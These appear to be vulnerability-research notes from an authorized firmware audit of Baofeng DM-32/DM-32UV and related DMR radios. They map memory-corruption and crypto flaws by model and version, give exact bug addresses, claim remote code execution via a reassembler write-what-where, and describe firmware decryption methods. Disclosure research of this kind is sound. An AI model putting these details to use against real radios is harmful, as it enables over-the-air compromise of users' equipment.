<a id="doc-firmware-audited-firmware-audit-scope-md"></a>
## Firmware/audited_firmware/AUDIT_SCOPE.md

<a id="doc-firmware-audited-firmware-audit-scope-md--audited-firmware--scope--provenance"></a>
### Audited firmware — scope & provenance

The DM-32UV stock images that were reverse-engineered for this work, plus pointers to the wider
family audit. These are the *analysis inputs* (clean/original), not the modded image (see
`../modded_stock_debuglink/`). Which of these are confirmed vulnerable is in `../known_vulnerable/`.

Target platform: Baofeng DM-32UV (DP570UV), C-SKY CK803S, HR-C7000 baseband, Micrium µC/OS-III,
XIP @ 0x03000000.

<a id="doc-firmware-audited-firmware-audit-scope-md--stock_032---the-version-running-on-the-bench-radios-primary-audit-target"></a>
#### stock_032/  — the version running on the bench radios (primary audit target)
- `restore_stock_032_app.bin` (901,120 B) — the **clean .032 app region** (restore point; flashing this
  back returns a radio to unmodified stock).
- `DM-32_flash_dump.zip` — the raw SPI-flash dump the disassembly was produced from.
- `progmem_stock_DP570UV_20260926_FULL.bin` (1 MB) — full progmem stock image.
- `GD25Q80_xip_0x03000000.dis` (17 MB) — application disassembly (XIP base 0x03000000); the authoritative
  artifact for address-literal cross-references. ⚠️ `csky-elf-objdump` mis-decodes some 32-bit insns as
  `.long`; trust cross-refs + live peeks over its decode.
- `app_ram_0x10000.dis` — RAM-image disassembly (base 0x10000).

> Note: GitHub ".032" = the same build (BFUV32-V2 wrapper). The 2026-11-26 bench radio was v1.01.046;
> geometry is binary-identical to .032 in the relevant parsers.

<a id="doc-firmware-audited-firmware-audit-scope-md--stock_048_official---the-public-update-also-analyzed-also-vulnerable"></a>
#### stock_048_official/  — the public update (also analyzed, also vulnerable)
- `DM32_L01_048_20250821.bin` (860,416 B) — official Baofeng DM-32UV firmware **v1.01.048**.
- `IRAM_dm32.00.01.048.bin` — the .048 IRAM segment.

<a id="doc-firmware-audited-firmware-audit-scope-md--wider-family-audit-binaries-not-copied-here--they-live-in-the-research-tree"></a>
#### Wider family audit (binaries NOT copied here — they live in the research tree)
Audited for the same parser classes; summarized in `../known_vulnerable/` and the research tree:
- **DM-1801 / BF-1801 / BF-860** (OpenGD77-derived): all versions V2.1.9→V3.2.4 binary-confirmed vulnerable
  (reassembler write-what-where). `~/Documents/dm32_mi_research/dm1801_dl/`.
- **DM-1701 / MD-UV380 / MD-2017** (TYT STM32): V02.03 decrypted; native reassembler unaudited.
  `~/Documents/dm32_mi_research/dm1701_dl/`.
- **RT-4D (FM100B / Beken)**: separate SoC; no RX memory-corruption confirmed. `RT4D_RX_AUDIT.md`.
- **RD-5R, Retevis HD1/RT3S/RT72/RT73/RT90/RT97L**: see `RETEVIS_IMPACT.md` / `firmware/`.
- **Ferrite RT-950** (Rust): slice-panic RF DoS. `ferrite-rt950-audit` memory note.


---

<a id="doc-firmware-known-vulnerable-impact-matrix-md"></a>
## Firmware/known_vulnerable/IMPACT_MATRIX.md

<a id="doc-firmware-known-vulnerable-impact-matrix-md--dmr-radio-vulnerability-impact-matrix--brand--model--rebrand--bug-class"></a>
### DMR radio vulnerability impact matrix — brand / model / rebrand × bug class

**Date:** 2026-11-26. Authorized coordinated-disclosure research on the owner's own equipment. Every "confirmed"
cell rests on **binary analysis** of a legitimately-obtained image (or open-source review); candidates and
not-checked items are marked as such. Firmware binaries are not committed (copyright); see `firmware_sweep/`,
`emu_rd5r/`, `emu_gd77/`, `bulk_audit/` for tooling, PoCs and method.

**Status marks:** ✔ confirmed present (binary) · ✘ confirmed absent (binary/source) · ~ candidate (lineage/identity,
not binary-verified here) · ? not systematically checked · · N/A for this platform.

---

<a id="doc-firmware-known-vulnerable-impact-matrix-md--0-per-bug-class--vulnerable-vendormodel-combos-the-short-answer"></a>
#### 0. Per-bug-class → vulnerable vendor/model combos (the short answer)
**M1 — received-APRS/text `memcpy` → 80 B stack (CWE-120/787):** **Baofeng DM-32, DM-32UV** — incl. SKUs/rebrands
**DM-32E, DM-32C, FT-399DMR (Taiwan), "Fanti"**, all firmware builds `032→049` + `NRF`/`Fanti`/`HR-Vocoder 00.*`;
**DM-36** candidate. *(DP570UV codebase only.)* **On-air hardware DoS NOT yet reproduced** (static root cause proven; crafted frames not received by the radio in a 2026-11-26 re-test).

**M2 — OOB index / offset store from a received value = write-what-where (CWE-787/123):** two independent codebases —
(a) **DP570UV:** Baofeng **DM-32 / DM-32UV** (+ the same rebrands as M1) via bug#2; (b) **MK22/OpenGD77:** Radioddity
**GD-77 (=TYT MD-760)**, **GD-77S (=TYT MD-750)**, Baofeng **RD-5R (=DM-5R / "BF-5R")**, and **DM-1801 / DM-1801A V1
(=DM-860)** *candidate*. Dynamically proven on the real Cortex-M4 for RD-5R and GD-77.

**M3 — `strcpy`/`strcat` unbounded:** no confirmed received-data bug; **RD-5R** has a `strcpy` primitive (`0x29910`,
caller-reach unconfirmed). **M4 `sprintf-%s`, M5 fmt-arg, M6–M13:** **no vulnerable model** (swept — see §3).

**Crypto — C1 constant-IV / MI reuse:** Baofeng **DM-32 / DM-32UV** (fixed in fw **049**). **C2 MI-from-`rand()`:**
**DM-32UV** (**still present in 049**). **C3 Basic-Privacy-only & C4 `.sgl` key recovery:** the **MK22/OpenGD77 lineage-B**
family — GD-77, GD-77S, RD-5R/DM-5R (+ TYT/Baofeng rebrands).

**Not vulnerable to any class (binary-confirmed):** Radioddity **GD-88 (=Kydera DR-880UV)**, Retevis **RT-73
(=Kydera CDR-300UV)**, Radioddity **DB25-D (=Kydera DR-300UV)**; the TYT **MD-380/390/UV380/UV390/MD-9600/MD-2017 +
DM-1701** STM32 family (= Retevis **RT3/RT8/RT-3S/RT-90/RT-82/RT-84**); **AnyTone** AT-D868/878/578 (= **BTECH
DMR-6X2**, **Alinco DJ-MD5**); **Connect Systems CS800D**; **OpenGD77**; BF-F8HP PRO; UV-32; DR-1801UV.

---

<a id="doc-firmware-known-vulnerable-impact-matrix-md--1-bug-class-catalogue-every-class-we-considered-with-how-far-it-was-actually-checked"></a>
#### 1. Bug-class catalogue (every class we considered, with how far it was actually checked)

<a id="doc-firmware-known-vulnerable-impact-matrix-md--memory-corruption-classes"></a>
##### Memory-corruption classes
| # | Code | Class (CWE) | Coverage across the fleet |
|---|---|---|---|
| M1 | **rx-memcpy** | received-length `memcpy`/`memmove` into a fixed buffer (CWE-120/787) | **swept all** (core hunt) — this is DP570UV **bug#1** |
| M2 | **rx-index** | OOB **array-index / offset store from a received value** → write-what-where (CWE-787/123). *Lowest precondition.* | **swept all** — this is DP570UV **bug#2** and the HR-C6000 **reassembler (B)** |
| M3 | **strcpy** | `strcpy`/`strcat` unbounded NUL copy of received data (CWE-120) | **inventoried** (shape scan); callers spot-checked |
| M4 | **sprintf-%s** | received `%s` into a fixed `sprintf`/`snprintf` buffer (CWE-120) | **swept** (C-SKY per-caller liveness; ARM counts) |
| M5 | **fmt-arg** | `printf`/`syslog`/`sprintf` with an **attacker-controlled FORMAT argument** (CWE-134) | **checked** (C-SKY printf primitive found + gated) |
| M6 | **sscanf-%s** | unbounded `sscanf`/`strtok` field into fixed buffer | **swept → none** (no scanf symbol/usage) |
| M7 | **int-ovf-alloc** | integer overflow → **undersized `malloc`** → heap overflow (CWE-190→122) | **swept → none** (allocs bounded/to-fit) |
| M8 | **sign-len** | signed/unsigned **length confusion** (negative → huge copy) (CWE-195) | **swept → none isolable** (signed loops = noise) |
| M9 | **off-by-one** | `buf[len]=0` / `len+1` past end (CWE-193) | **swept → none** beyond M1/M2 |
| M10 | **alloca/VLA** | `alloca`/VLA with a received size → stack clash (CWE-770) | **swept → none** (ARM 0; C-SKY bounded/artifacts) |
| M11 | **uaf/double-free** | use-after-free / double-free on a received/retransmit path (CWE-416/415) | **swept → none found** (no free; fixed buffers) |
| M12 | **type-confusion** | tag-dispatched RX union / wrong struct cast (CWE-843) | **swept → none** (dispatches validate the tag) |
| M13 | **ring-wrap** | ring-buffer index-wrap math error (CWE-787) | **swept → none** (masks are field ops; ring sized OK) |

<a id="doc-firmware-known-vulnerable-impact-matrix-md--crypto--math-classes"></a>
##### Crypto / math classes
| # | Code | Class | Coverage |
|---|---|---|---|
| C1 | **const-IV** | DMR **constant-IV / MI keystream reuse** (MI in clear, OFB; repeats → Vigenère) | **confirmed** DM-32 (fixed fw 049) |
| C2 | **MI-rand** | MI/IV from **unseeded `rand()`** (predictable, repeats) | **confirmed** DM-32UV (still in 049) |
| C3 | **BP-only** | **Basic-Privacy-only / no real IV** (trivial keystream) | lineage-B family |
| C4 | **sgl-key** | `.sgl` firmware cipher — **zero-byte-density single-offset key recovery** | lineage-B `.sgl` |

---

<a id="doc-firmware-known-vulnerable-impact-matrix-md--2-per-model-matrix-classes-with-per-model-verdicts"></a>
#### 2. Per-model matrix (classes with per-model verdicts)

<a id="doc-firmware-known-vulnerable-impact-matrix-md--platform-a--dp570uv-c-sky-ck803s--hr-c7000-hw--hongruan-hr_c7000--dahua-dh4570--vulnerable"></a>
##### Platform A — "DP570UV" (C-SKY CK803S + HR-C7000; HW = Hongruan HR_C7000 = Dahua DH4570) — **VULNERABLE**
| Brand | Model | Rebrand / remodel (same FW/HW) | M1 | M2 | M3 | M4 | M5 | C1 | C2 |
|---|---|---|:-:|:-:|:-:|:-:|:-:|:-:|:-:|
| Baofeng | **DM-32** | — | ✔ | ✔ | ? | ✘ | ✘ | ✔ | ✔ |
| Baofeng | **DM-32UV** | DM-32E / DM-32C (SKUs); **FT-399DMR** (Taiwan); **"Fanti"** (NRF.02); unnamed DP570UV OEM | ✔ | ✔ | ? | ✘ | ✘ | ✔(fixed 049) | ✔ |
| Baofeng | **DM-36** | answers `DP570UV`, same CPS 1.60 / DM-3x driver (no image) | ~ | ~ | ? | ? | ? | ~ | ~ |

M1 = **static root cause proven; on-air hardware DoS NOT yet reproduced** (re-test: radio showed no RX of the crafted frames); M2 = **dynamically-proven write-what-where** in emulation (register+PC control). Builds
confirmed: `01.01.032→049`, `01.02.046`, `L01.048`, **NRF_049 (=FT-399DMR)**, **Fanti_049**, **HR-Vocoder `00.*`**.
M4/M5 ✘: all `%s` format strings compiled-out/dead; the one live `%s` (`"%sKM/H"`) is a local speed display. UV-32 =
analog-only (no DMR RX → not a target).

<a id="doc-firmware-known-vulnerable-impact-matrix-md--platform-e--kydera-dr-xxxuv-c-sky--hr-c7000-gd-88-codebase--not-dp570uv--not-vulnerable"></a>
##### Platform E′ — "Kydera DR-xxxUV" (C-SKY + HR-C7000, GD-88 codebase — NOT DP570UV) — **not vulnerable**
| Brand | Model | Rebrand / remodel | M1 | M2 | M3 | M4 | M5 |
|---|---|---|:-:|:-:|:-:|:-:|:-:|
| Radioddity | **GD-88** | = **Kydera DR-880UV** | ✘ | ✘ (bounded `cmplti 3`) | ? | ✘ | ✘ |
| Retevis | **RT-73** | = **Kydera CDR-300UV** | ✘ | ✘ | ? | ✘ | ✘ |
| Radioddity | **DB25-D** | = **Kydera DR-300UV** | ✘ | ✘ | ? | ✘ | ✘ |

M4/M5 ✘: 0 of 79 `%s` sinks code-referenced (all dead debug); the printf/log fn (`0x306d204`) is **debug-flag-gated**
with dead format strings → no reachable `sprintf`/format-arg sink. Reassembler bounded by fixed frame geometry.

<a id="doc-firmware-known-vulnerable-impact-matrix-md--platform-b-mk22--opengd77-donor-stock-nxp-mk22--hr-c6000--the-confirmed-lineage-b--vulnerable"></a>
##### Platform B-MK22 — OpenGD77-donor stock (NXP MK22 + HR-C6000) — the confirmed **lineage B** — **VULNERABLE**
| Brand | Model | Rebrand / remodel | M2/B | M4 | M3 | C3 | C4 |
|---|---|---|:-:|:-:|:-:|:-:|:-:|
| Radioddity | **GD-77** | = **TYT MD-760** | ✔ | ✘ | ✘ | ✔ | ✔ |
| Radioddity | **GD-77S** | = **TYT MD-750** | ✔ | ✘ | ? | ✔ | ✔ |
| Baofeng | **RD-5R** | = **DM-5R** / "BF-5R" (FCC 2AJGM-DM5R) | ✔ | ✘ | ✔ (`strcpy@0x29910`) | ✔ | ✔ |
| Baofeng | **DM-1801 / 1801A (V1)** | = **DM-860** | ~ | ? | ? | ~ | ~ |

B = **dynamically proven** on the real Cortex-M4 (`emu_rd5r/`, `emu_gd77/` — far-OOB write + write-what-where onto
the reassembler's own counter). Per-version bug sites pinned. M3: RD-5R has a real `strcpy` (caller reach = minor
follow-up). C4: `.sgl` key recovered by zero-density offset search.

<a id="doc-firmware-known-vulnerable-impact-matrix-md--platform-b-stm32--md380tools-stock-stm32f405--hr-c6000--hr-c5000--not-vulnerable"></a>
##### Platform B-STM32 — md380tools stock (STM32F405 + HR-C6000 / HR-C5000) — **not vulnerable**
MD-380/390/446 (=Retevis RT3/RT8, C5000), MD-UV380/390 (=RT-3S), MD-9600 (=RT-90), MD-2017 (=RT-82), DM-1701 (=RT-84):
**M2/B ✘** (`search_gd77` cluster 0; vulnerable block absent); **M4 ✘** (≈0 `%s`). DM-1701 RX-audit cleared; the
family shares one codebase (MD-UV380 ↔ DM-1701 = 75k windows). Different MCU+codebase from Platform B-MK22.

<a id="doc-firmware-known-vulnerable-impact-matrix-md--platform-c--anytone-qixiang-arm-cortex-m--sicomm-sct3258hf6853--not-hr-cxxxx"></a>
##### Platform C — AnyTone "Qixiang" (ARM Cortex-M + SICOMM SCT3258/HF6853 — not HR-Cxxxx)
| Brand | Model | Rebrand / remodel | M1 | M2 | M4 | M5 | M13 |
|---|---|---|:-:|:-:|:-:|:-:|:-:|
| AnyTone | **AT-D878UV / D868UV / D578UV** | = **BTECH DMR-6X2 / 6X2 PRO**, **Alinco DJ-MD5** | ~¹ | ✘ (bounded `cmp#0x41`) | ✘ | ✘ | ✘ (0x7FF-masked) |
| AnyTone | **AT-D168 / D168UV** | (Auctus A6 **MIPS** SoC) | ? | ? | ? | ? | ? |

¹ one **unclamped** `memcpy` candidate (`0x08081a36`) behind an **internal** message queue — OTA reachability not
confirmed → flagged, not claimed. No GD-77-class reassembler; no shared code with the vulnerable radios.

<a id="doc-firmware-known-vulnerable-impact-matrix-md--platform-f--connect-systems-csi-stm32f405--hr-c6000--sky72310"></a>
##### Platform F — Connect Systems "CSI" (STM32F405 + HR-C6000 + SKY72310)
Connect Systems **CS800D** (+ CS800 / CS580 / DR-5XX0): **decrypted** (`cs800_0` XOR); **M2/B ✘** (fingerprint 0),
**M4 ✘**; separate codebase (≤287-B shared runs); first-pass clean; full CSI-parser RE = low-priority follow-up.

<a id="doc-firmware-known-vulnerable-impact-matrix-md--confirmed-negative--different-hardware"></a>
##### Confirmed-negative / different hardware
**OpenGD77** (open replacement fw — source-clean, fixed 27/12-B reads) · **BF-F8HP PRO** (analog) · **Baofeng
DR-1801UV** (Auctus A6/MIPS) · **Baofeng UV-32** (analog, no DMR RX) · older **TYT MD-380** (HR-C5000).

---

<a id="doc-firmware-known-vulnerable-impact-matrix-md--3-m6m13-sweep--done-reality-not-gaps"></a>
#### 3. M6–M13 sweep — DONE (reality, not gaps)
Swept across representatives of all 6 platforms (DM-32 C-SKY, GD-88 C-SKY, GD-77 + RD-5R + MD-UV380 + AnyTone-D878 +
CS800D ARM) with the detectors in `bulk_audit/csky_sinks/` (`arm_sweep.py`, `csky_sweep.py`). **No new confirmed bug
in any of M6–M13.** Per class:
- **M6 sscanf-%s — none.** No `sscanf`/`scanf`/`strtok` symbol or usage in any image; received DMR data is not parsed
  through a scanf-family sink. (GPS NMEA, where present, is custom/local-serial, not the OTA path.)
- **M7 int-overflow→undersized-alloc — none found.** GD-88's data allocs are **bounded** (`malloc`-to-fit the
  received bit-length, or `andi`-capped); no `malloc(a*b)`/`malloc(len+k)` of received values that can wrap.
- **M8 signed/unsigned length confusion — no isolable instance.** Signed-bounded copy loops are ubiquitous (ordinary
  `for` counters: GD-77 103, RD-5R 154, AnyTone 979…) = noise; none isolates as a received length taken through a
  **signed** bound then used **unsigned**. The real length bugs are M1/M2.
- **M9 off-by-one — none isolated** (no separate instance beyond the M1/M2 length bugs).
- **M10 alloca/VLA — none.** ARM: **0** variable-SP allocs on every image (fixed frames). C-SKY: GD-88's 4 are
  **bounded** (`andi #0x1FC`=508 cap; and a compiler **stack-clash page-probe** loop); DM-32's 12 "hits" are a
  **data table decoded as code** (`.long`/`mulsh r2,sp` garbage), not real `subu sp`.
- **M11 use-after-free / double-free — none found.** No `free` symbol; the reassemblers use **fixed/managed** buffers
  (not per-frame malloc/free), so no retransmit/abort double-free path surfaced. (Not statically exhaustive.)
- **M12 type confusion — none found.** The DMR data-type dispatches examined **validate the tag before use**
  (GD-88 `cmplti 3`; AnyTone `cmp #0x41`), so no mis-cast of a received type.
- **M13 ring-buffer wrap — none.** `and #2^n-1` masks are common field extractions, not ring indices; the one real
  ring (AnyTone's 2048-B SPI ring) is correctly `0x7FF`-masked.

**Net:** the only confirmed memory-corruption classes remain **M1 (rx-memcpy)** and **M2 (rx-index / write-what-
where)**; M3–M13 are swept and clean (candidates on inspection were benign/bounded/noise), except the two honest
residuals already noted: RD-5R's `strcpy` caller-reach (M3) and AnyTone's one internal-queue unclamped memcpy (M1¹).

---

<a id="doc-firmware-known-vulnerable-impact-matrix-md--4-cross-reference-summary-brand--rebrand-same-firmwarehardware"></a>
#### 4. Cross-reference summary (brand ↔ rebrand, same firmware/hardware)
- **GD-77 = TYT MD-760** · **GD-77S = TYT MD-750** · **RD-5R = DM-5R = "BF-5R"** · **DM-1801 = DM-860**
- **GD-88 = Kydera DR-880UV** · **RT-73 = Kydera CDR-300UV** · **DB25-D = Kydera DR-300UV**
- **MD-UV380/390 = Retevis RT-3S** · **MD-9600 = RT-90** · **MD-2017 = RT-82** · **DM-1701 = RT-84** · **MD-380/390 = RT3/RT8**
- **AnyTone D868/878/578 = BTECH DMR-6X2(/PRO) = Alinco DJ-MD5**
- **Retevis fleet (HTs + repeaters):** see `RETEVIS_IMPACT.md` (an earlier external reference absent from the upstream tree). Binary-reconfirmed this round:
  **RT-3S / RT-90** = TYT MD-UV380 / MD-9600 (B-STM32, **not vuln** — decrypted STM32 VT, MK22 cluster 0, 65k shared
  windows with the cleared RT-84); **RT-73** = Kydera CDR-300UV (C-SKY+HR-C7000 platform E′, **not vuln**).
  **No Retevis runs lineage A or the vulnerable lineage B**; HD1/HD2/RT-83/RT-72/RT-81/RT-52 are blockers (firmware
  restricted / runtime-downloaded / not published), none a known vulnerable-lineage rebrand.
- **DM-32UV = DM-32E/DM-32C (SKUs) = FT-399DMR (Taiwan) = "Fanti"**; HR-C7000 SoC **= Dahua DH4570**

<a id="doc-firmware-known-vulnerable-impact-matrix-md--5-bottom-line"></a>
#### 5. Bottom line
The received-frame overflow is a property of the **firmware lineage, not the baseband silicon**, on BOTH basebands:
**HR-C6000** → MK22/OpenGD77-donor **vulnerable** vs STM32/md380tools **not**; **HR-C7000** → DP570UV/DM-32
**vulnerable** vs Kydera DR-xxxUV/GD-88 **not**. The confirmed memory-corruption classes are **M1 (rx-memcpy)** and
**M2 (rx-index / write-what-where)**; **M3–M5** are cleared or inventoried where checked; **M6–M13** remain honest
coverage gaps. No public CVE/advisory exists for this bug class — novel first-report.


---

<a id="doc-firmware-known-vulnerable-vulnerable-versions-md"></a>
## Firmware/known_vulnerable/VULNERABLE_VERSIONS.md

<a id="doc-firmware-known-vulnerable-vulnerable-versions-md--known-vulnerable-firmware--dm-32uv"></a>
### Known-vulnerable firmware — DM-32UV

Which firmware versions carry the two memory-corruption bugs, with per-version addresses and honest
status. The actual images are in `../audited_firmware/` (not duplicated here); this folder is the
manifest + impact writeups (`dm32-family-firmware-impact.md`, `IMPACT_MATRIX.md`).

Two distinct bugs (full detail in the APRSOverflow and FrameReassembler folders):
- **bug #1 — APRS/text store overflow** (`addAprsRecord`): `memcpy` into an 80-byte record, `len` clamped
  only ≤600 → saved return address at record+116.
- **bug #2 — DMR reassembler write-what-where** (`reassembler`): unbounded offset counter → arbitrary RAM write.

<a id="doc-firmware-known-vulnerable-vulnerable-versions-md--confirmed-vulnerable-versions"></a>
#### Confirmed-vulnerable versions

| Version | Model | bug #1 addr (memcpy) | bug #2 addr (reassembler) | Image in audited_firmware/ |
|---|---|---|---|---|
| **v1.01.032** | DM-32UV (DP570UV) | `addAprsRecord 0x03061fdc`, memcpy `0x030620bc` | `0x03024fd8` | `stock_032/` |
| **v1.01.048** | DM-32 / DM-32UV | `0x03060bc4` | `0x0302450c` | `stock_048_official/` |
| v1.01.046 | DM-32UV (bench) | binary-identical geometry to .032 | binary-identical | — (geometry matches .032) |
| v1.01.049 | DM-32UV | reported affected (MI-rand flaw note; overflow geometry carried forward) | — | — |

> The .032 addresses are the primary, fully-worked set (that is the image on the bench radios and the one
> the modded debuglink/backtrace tooling targets). The .048 addresses are from the family-impact audit.

<a id="doc-firmware-known-vulnerable-vulnerable-versions-md--honest-status-per-bug-do-not-overstate"></a>
#### Honest status per bug (do not overstate)
- **bug #2 (reassembler):** VALIDATED remote primitive — QEMU full-path **and** real hardware
  (arbitrary RAM write → tick-hook code-exec → visible LED-on RCE on real stock .032). This is the
  trusted, reproducible finding.
- **bug #1 (APRS store):** the **code defect is validated** (static RE + QEMU register/PC control). The
  earlier **"OTA DoS confirmed" claims are RETRACTED** (PSEARCH measurement artifacts); the exact 95 B
  frame swept **clean 76→600 B** under the fault-handler + display-liveness oracle on 2026-12-02. An
  **open lead** remains: the DMR text/SMS display path (`0x305e10c` → buffer `0x3f83c`, ~304 B before
  live display globals) — untested. See APRSOverflow/README.md.

<a id="doc-firmware-known-vulnerable-vulnerable-versions-md--not-affected-ruled-out"></a>
#### NOT affected (ruled out)
- Open-source DM-32 family (RadioFoundry and forks): Basic-Privacy-only crypto, not the stock parsers — clean.
- RT-4D (Beken SoC): separate image, no RX memory-corruption confirmed.
- Other Baofeng DMR on STM32/HR-C6000: different architecture, not these addresses.


---

<a id="doc-firmware-known-vulnerable-dm32-family-firmware-impact-md"></a>
## Firmware/known_vulnerable/dm32-family-firmware-impact.md

---
name: dm32-family-firmware-impact
description: Which Baofeng DMR models carry the two DM-32 overflows — DM-32 + DM-32UV v1.01.048 CONFIRMED (exact addrs); all other obtainable DMR firmware is a different platform (not affected)
metadata:
  type: project
  originSessionId: d736a61b-ba00-4587-9431-8354625c0635
  modified: 2026-11-27T00:06:56.849Z
---

**BULK CROSS-PLATFORM AUDIT (2026-11-26, commit e06efac, bulk_audit/). Answers "found them all + code reuse
across suppliers?": the HR-C6000 bug is FIRMWARE-LINEAGE-specific, NOT the silicon.** Two independent MCU
firmwares drive HR-C6000: (A) MK22/OpenGD77-donor = GD-77/GD-77S/RD-5R/DM-1801 = VULNERABLE; (B) STM32F405/
md380tools = MD-UV380/UV390/MD-9600/DM-1701/MD-2017 + Retevis RT-3S/RT-84/RT-90/RT-82 (+ MD-380/C5000) =
CONFIRMED NOT VULN (search_gd77 cluster=0, no block match; DM-1701 cleared shares 75k windows w/ MD-UV380 ->
branch inherits). A<->B share only ~100B driver idioms, NOT the 148B reassembler. AnyTone/BTECH (D878UV/DMR-6X2/
Alinco DJ-MD5) = SEPARATE platform (SICOMM SCT3258 baseband, raw ARM .CDD @0x08000000, NOT HR-Cxxxx); shares no
code (<=188 windows), no GD-77 bug; AnyTone's OWN DMR-parser analog-bug audit = FOLLOW-UP (not claimed). D168=
Auctus A6 MIPS (separate). **AnyTone RX FIRST-PASS done (bulk_audit/ANYTONE_RX_TRACE.md): D878UV V4.00 .CDD =
raw ARM Cortex-M @0x08000000, SP=0x20015720 reset=0x08004c91, 58-entry NVIC VT, ldr-literal addressing (50849
pool loads, only 9 movt), boot decompressor @0x08000164, HAL accessors are top call-graph leaves (0x08001912/16
= set reg +0x10/+0x14). Attack surface present (strings TalkerAlias@0x080a72df, 'SMS Data...', 'Aprs Data...',
'+APRS:'). BLOCKERS for a confident verdict: strings are table-indirect (pointer tables e.g. @0x0809f150) or
dead; memcpy not pinned (copy-loop candidates @0x08098cfc); SCT3258 baseband undocumented. NO analog bug found/
claimed; deep RE = dedicated GD-88-scale session. scratch: anytone_trace/{d878.dis(410227 insns),xref.py,
callgraph.py,disxref.py}. DMR-6X2 = OEM twin (26128 shared windows).**
**ANYTONE DEEP RX PASS DONE (bulk_audit/ANYTONE_RX_TRACE.md): memcpy=0x080830ce (byte, len=r2), 229 callers
triaged (121 const / 24 mem-sourced / 80 reg). Examined mem-sourced copies are BOUND-CHECKED (cmp #0x41 bgt skip
at 0x08086642/0x08087d02; cmp vs buf-size at 0x08089cb0 cluster) => AnyTone is DEFENSIVELY coded. ONE unclamped
candidate: 0x08081a36 in parser FUN_0x08081756 does memcpy(0x2000f657, msg+2, msg[3]+2), no len clamp, dst field
~36B (next struct @0x2000f67b). BUT msg comes from internal queue 0x2000f8f8 (polled by main loop, consumer
0x08081b06; also serialized out to TX/display buf 0x2000f7cc @0x08083650) => source NOT confirmed OTA, producer
not traced => FLAGGED not claimed. NO remote overflow confirmed. To close: trace 0x2000f8f8 producer (OTA vs USB),
buffer sizes, msg[3] upstream bound. STRAGGLERS: MD-2017/RT-82 D4.02 = OutSecurityBin/uv3x0 key = STM32F405 (CPU
ambiguity RESOLVED), fingerprint 0, 77822 shared windows w/ DM-1701 => CLEARED (md380tools family). AnyTone
D868UV/D578UV = same isolated platform (fingerprint 0).
**HR-C7000 STRAGGLERS DONE: Retevis RT-73 (=Kydera CDR-300UV) + Radioddity DB25-D (=Kydera DR-300UV) are C-SKY/
HR-C7000 (exact DM-32/GD-88 reset vec 2c 11 01 c0 20 64) but in the GD-88 "Kydera DR-xxxUV" codebase NOT DP570UV:
RT-73<->DB25-D=60206 windows (twins); RT-73/DB25-D<->GD-88=~38500 (580B runs) vs <->DM-32=14282 (<=128B = shared
HR-C7000 lib only). batch_sweep: DM-32 bug1/bug2/clamp ABSENT in both (DM-32 ctrl=VULN). => NOT vulnerable to the
DM-32 bug, same cleared Kydera codebase as GD-88. KEY: HR-C7000 has TWO C-SKY codebases = DP570UV (DM-32/32UV,
vuln) vs Kydera DR-xxxUV (GD-88/RT-73/DB25-D, not) — mirrors HR-C6000 MK22(vuln)-vs-STM32(not). CS800D (Connect
Systems CSI, STM32+HR-C6000+SKY72310): **DECRYPTED + audited.** CS800 container (radio_tool cs.rs): 0x80 header
(base=0x08000000+u32@0x00=0x08020000, image_size@0x14), body@0x80 = apply_xor(data, cs800_0.bin[256B], offset 0).
Validated (ent 7.94->6.53, VT SP=0x2001fa18 reset=0x080eb50d). GD-77 fingerprint cluster 0; shares only 3-4k
windows (<=287B runs) w/ HR-C6000 radios => SEPARATE CSI codebase, no shared vuln code. First-pass: no clean
unclamped copy (no obvious memcpy leaf, accessor-heavy like AnyTone) -> full CSI-parser RE = low-prio follow-up.
decrypted at bulk_audit/unwrapped/cs800d_dec.bin. MD-9800 nonexistent(=MD-9600). GD-73 diff arch (not pulled). Firmware
download: RT-73 ailunce.com/Assets/file/RT73%20FW-20210923.zip; DB25-D radioddity.s3 (bucket listable, NOT
radioddity.com/downloads which 301s to transportr.io — treat as hijack). Commits pushed (HR-C7000-straggler commit).** 4096B DSP/codec LUT byte-identical across GD-77/GD-88/DM-32 (supplier asset).
TOOLS: bulk_audit/{reuse_matrix.py (window-hash reuse map), bugblock_hunt.py (masked 148B block), unwrap_tyt.py}.
**TYT "OutSecurityBin" DECRYPT (reusable): region table@0x80, data@0x100, repeating-XOR w/ radio_tool per-model
1024B key (raw.githubusercontent.com/v0l/radio_tool/main/rust/crates/firmware/ciphers/{md380,uv3x0,md9600,
dm1701}.bin); unwrap_tyt.py auto-picks key by entropy, validated == known-good dm1701_code.bin.** AnyTone fw =
.CDD (raw ARM, .spi is 51B manifest) inside CPS zips on support.bridgecomsystems.com / baofengtech.com. STM32
raw bins: md380.org/firmware/orig/, files.ham-dmr.be/Firmware/Tyt/, notzaleewa/TYT_MD-UV3X0_firmware.

Firmware-family sweep for the bounty (2026-11-25, background subagent + my byte-sig confirmation). Goal:
which Baofeng DMR models' latest firmware carry bug#1 ([[dm32-stock-aprs-overflow]]) and bug#2
([[dm32-stock-lc-oob]]). Downloads kept per-model (untrusted, read-only) in ~/Documents/dm32_mi_research/
baofeng_fw/<model>/ (233M; copied out of the ephemeral scratchpad); agent report baofeng_fw/IMPACT_MATRIX.md;
my confirmation tool vuln_sig_search.py; multi-model submission parser_audit/DM32_FAMILY_BOUNTY_SUBMISSION.md.

**IMPACTED (both bugs):** the HR_C7000 / C-SKY CK803S / DP570UV platform only — **DM-32 and DM-32UV**.
- DM-32 (plain): the reference target (bug#1 @0x03061fdc, bug#2 @0x03024fd8), full PoCs. Its firmware is NOT
  on the public download page — only DM-32UV is.
- **DM-32UV v1.01.048 (2025-08-21), file DM32_L01_048_20250821.bin (860,416 B): BOTH BUGS CONFIRMED, exact
  relocated addresses**, by relocation-invariant opcode byte-match (no C-SKY disassembler needed; register+
  struct-offset encodings are build-invariant, only the pc-relative bsr shifts — wildcard it). Unique single
  matches, byte-identical to stock:
  - bug#2 reassembler inner block: stock 0x03025064 -> **v048 0x0302450c** (incl. the uncapped `offset+=len;
    st.w (r5,0x384)` — the defect itself is byte-for-byte present).
  - bug#1 addAprsRecord record memcpy: stock 0x030620b4 -> **v048 0x03060bc4** (addi r4,r14,16=sp+16 dst;
    ld.w src/len; memcpy).
  - v048 base VA 0x0300C000, image starts at file 0x100 (VA = 0x0300C000 + fileoff - 0x100). No fix in the
    changelog (feature/capacity only). Lineage: DP570UV, DM32.01.L01.048, uC/OS-III, DM-32 pointer map.

**NOT AFFECTED (different platform):** RD-5R (STM32F405+HR-C6000, .sgl encrypted), DM-1701, DM-1801/1801 Pro
(STM32+HR-C6000, OpenGD77 lineage), DM-5R (HR-C6000), DR-1801UV (AUCTUS A6) — all ARM/HR-C6000, not the
C-SKY/HR_C7000 DM-32 codebase.
